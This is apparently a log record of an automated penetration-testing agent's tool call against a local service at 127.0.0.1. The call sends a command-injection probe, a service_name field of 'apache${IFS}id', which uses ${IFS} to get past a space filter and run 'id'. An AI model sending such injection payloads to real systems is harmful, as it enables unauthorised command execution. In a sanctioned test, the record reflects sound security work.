# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察 400 拒绝或异常响应","directly_call_identifier":"bypass_ifs_1","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32856","body":"{\"service_name\": \"apache${IFS}id\"}","concurrent":1,"content-type":"application/json","method":"POST","paths":"/check_service","timeout":10},"identifier":"bypass_ifs_apache","next_movements":[],"server_name":""}
```

